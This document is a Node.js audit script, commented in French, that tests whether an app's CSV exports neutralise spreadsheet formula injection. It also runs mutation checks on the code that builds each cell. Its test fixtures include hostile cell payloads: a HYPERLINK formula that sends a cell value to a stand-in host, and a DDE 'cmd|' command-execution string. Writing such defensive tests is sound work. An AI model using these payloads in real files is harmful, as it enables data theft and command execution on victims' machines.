// ═══════════════════════════════════════════════════════════════════════════
// AUDIT : UNE CELLULE D'EXPORT N'EST JAMAIS UNE FORMULE (29 déc., revue argent n° 1-2)   node scripts/audit-csv-sans-formule.cjs [--mutation]
// ═══════════════════════════════════════════════════════════════════════════
// Les exports CSV d'Argent portent du texte écrit par d'autres (titre d'un article acheté, nom et adresse tapés par un acheteur).
//   C1 EXÉCUTE src/celluleCsv.js : « =HYPERLINK(…) », « @SUM », « +x », « -x », tabulation, retour chariot ⇒ précédés d'une
//      apostrophe ; un nombre (« -12,50 », « +3 », « -5 % ») et le texte ordinaire restent tels quels.
//   C2 chaque fabricant de cellule CSV de la zone Argent (toute ligne qui double les guillemets d'une cellule) passe par `sansFormule`.
//   C3 EXÉCUTE recapCsv (src/facturationElectronique.js) avec un titre piégé : la cellule sort neutralisée.
// `--mutation` : la règle affaiblie (le préfixe retiré, un fabricant sans `sansFormule`) doit rendre l'audit ROUGE.
'use strict';
const path = require('path'), fs = require('fs'), os = require('os');
const RACINE = path.join(__dirname, '..');
let ko = 0, ok = 0; const dit = (c, m, d) => { if (c) ok++; else ko++; console.log((c ? '  ✅ ' : '  ❌ ') + m + (d ? ' — ' + d : '')); };
const FICHIERS = ['src/exportComptable.js', 'src/exportUrssaf.js', 'src/registresConformes.js', 'src/dac7Comptes.js', 'src/recapMois.js', 'src/livrePolice.js', 'src/facturationElectronique.js', 'src/ecrans/Compta.jsx',
  // (29 déc., revue Ventes n° 25-28) l'export « Exporter en tableur » de Ventes, le rapport et le bilan, la série, le registre Pro
  'src/ecrans/Comptabilite.jsx', 'src/selectionSerie.js', 'src/facturePro/registre.js'];
const sansCommentaires = (t) => t.split('\n').map((l) => (/^\s*\/\//.test(l) ? '' : l)).join('\n');

async function tourner(mutation) {
  ko = 0; ok = 0;
  const dossier = fs.mkdtempSync(path.join(os.tmpdir(), 'csv-formule-'));
  let cel = fs.readFileSync(path.join(RACINE, 'src', 'celluleCsv.js'), 'utf8');
  if (mutation === 'prefixe') cel = cel.replace(`? "'" + s : s`, '? s : s');
  const lus = Object.fromEntries(FICHIERS.map((f) => [f, fs.readFileSync(path.join(RACINE, f), 'utf8')]));
  if (mutation === 'fabricant') lus['src/recapMois.js'] = lus['src/recapMois.js'].replace('const s = sansFormule(v);', "const s = String(v == null ? '' : v);");
  if (mutation === 'facture') lus['src/ecrans/Compta.jsx'] = lus['src/ecrans/Compta.jsx'].replace("r.map(c=>`\"${sansFormule(c).replace(", "r.map(c=>`\"${String(c).replace(");
  if (mutation === 'ventes') lus['src/ecrans/Comptabilite.jsx'] = lus['src/ecrans/Comptabilite.jsx'].replace("r.map(c=>`\"${sansFormule(c).replace(", "r.map(c=>`\"${String(c).replace(");
  if (mutation === 'serie') lus['src/selectionSerie.js'] = lus['src/selectionSerie.js'].replace('const t = sansFormule(S(v));', 'const t = S(v);');
  // C1
  fs.writeFileSync(path.join(dossier, 'celluleCsv.mjs'), cel);
  const { sansFormule } = await import('file://' + path.join(dossier, 'celluleCsv.mjs'));
  const piege = ['=HYPERLINK("https://x.example/?d="&A1,"Nike")', '@SUM(A1:A9)', '+cmd|x', '-cmd', '\t=1', '\r=1', "=cmd|' /C calc'!A0"];
  dit(piege.every((x) => sansFormule(x) === "'" + x), 'C1 une cellule qui commence par = + - @ tabulation ou retour chariot est précédée d’une apostrophe', piege.map((x) => JSON.stringify(sansFormule(x))).join(' '));
  const sains = ['-12,50', '+3', '-5 %', '1 234,00', 'Nike Air', '', '-', 'Dupont = ami'];
  dit(sains.every((x) => sansFormule(x) === x) && sansFormule(null) === '', 'C1 un nombre, un tiret seul et le texte ordinaire restent tels quels', sains.map((x) => JSON.stringify(sansFormule(x))).join(' '));
  // C2
  for (const f of FICHIERS) {
    const t = sansCommentaires(lus[f]);
    const lignes = t.split('\n').filter((l) => /replace\(\/"\/g, ?'""'\)/.test(l));
    const sans = lignes.filter((l) => !/sansFormule\(/.test(l));
    dit(lignes.length > 0 && !sans.length && (f === 'src/celluleCsv.js' || /import \{ sansFormule \} from '\.\.?\/celluleCsv\.js'/.test(t)), `C2 ${f} : ${lignes.length} fabricant(s) de cellule, tous par \`sansFormule\``, sans.map((l) => l.trim().slice(0, 90)).join(' | '));
  }
  // C3 recapCsv exécuté
  const esbuild = require(path.join(fs.realpathSync(path.join(RACINE, 'node_modules')), 'esbuild'));
  let fe = lus['src/facturationElectronique.js'];
  if (mutation === 'prefixe') fe = fe.replace("from './celluleCsv.js'", "from '" + path.join(dossier, 'celluleCsv.mjs').replace(/\\/g, '/') + "'");
  await esbuild.build({ stdin: { contents: fe, resolveDir: path.join(RACINE, 'src'), sourcefile: 'facturationElectronique.js', loader: 'js' }, bundle: true, format: 'esm', platform: 'node',
    outfile: path.join(dossier, 'fe.mjs'), external: ['pdf-lib'], logLevel: 'silent', loader: { '.js': 'jsx', '.mjs': 'js' } });
  const { recapCsv } = await import('file://' + path.join(dossier, 'fe.mjs'));
  const csv = recapCsv({ ym: '2026-12', partiel: false, manques: [], lignes: [{ ts: Date.parse('2026-12-03T10:00:00Z'), plateforme: 'Vinted', eur: 12.5, id: '1', titre: '=HYPERLINK("https://x.example","Nike")' }], centimes: 1250, n: 1 }, null);
  dit(csv.includes(`"'=HYPERLINK(""https://x.example"",""Nike"")"`) && !/;"=HYPERLINK/.test(csv), 'C3 recapCsv : le titre piégé sort neutralisé', csv.split('\n').slice(-3, -2).join(''));
  // C4 (29 déc., revue Ventes n° 26) ligneCsv (toutes les actions « Exporter » en série) EXÉCUTÉE : un titre piégé sort neutralisé, un montant reste un nombre
  await esbuild.build({ stdin: { contents: lus['src/selectionSerie.js'], resolveDir: path.join(RACINE, 'src'), sourcefile: 'selectionSerie.js', loader: 'js' }, bundle: true, format: 'esm', platform: 'node',
    outfile: path.join(dossier, 'serie.mjs'), logLevel: 'silent' });
  const { ligneCsv } = await import('file://' + path.join(dossier, 'serie.mjs'));
  const l = ligneCsv(['=HYPERLINK("https://x.example")', '-12,50', '@SUM(A1)']);
  dit(l === `"'=HYPERLINK(""https://x.example"")";-12,50;'@SUM(A1)`, 'C4 ligneCsv : formule neutralisée, montant intact', l);
  return ko;
}
(async () => {
  if (process.argv.includes('--mutation')) {
    let tous = true;
    for (const m of ['prefixe', 'fabricant', 'facture', 'ventes', 'serie']) { console.log(`── mutation ${m}`); const k = await tourner(m); console.log(k ? `  → rouge (${k}) : attendu` : '  → VERT : la mutation n’est pas vue'); if (!k) tous = false; }
    console.log(tous ? '\n✅ chaque mutation rend l’audit rouge' : '\n❌ une mutation passe'); process.exit(tous ? 0 : 1);
  }
  const k = await tourner(null);
  console.log(k ? `\n❌ ${k} échec(s) · ${ok} ✅` : `\n✅ tout est vert · ${ok} ✅`);
  process.exit(k ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
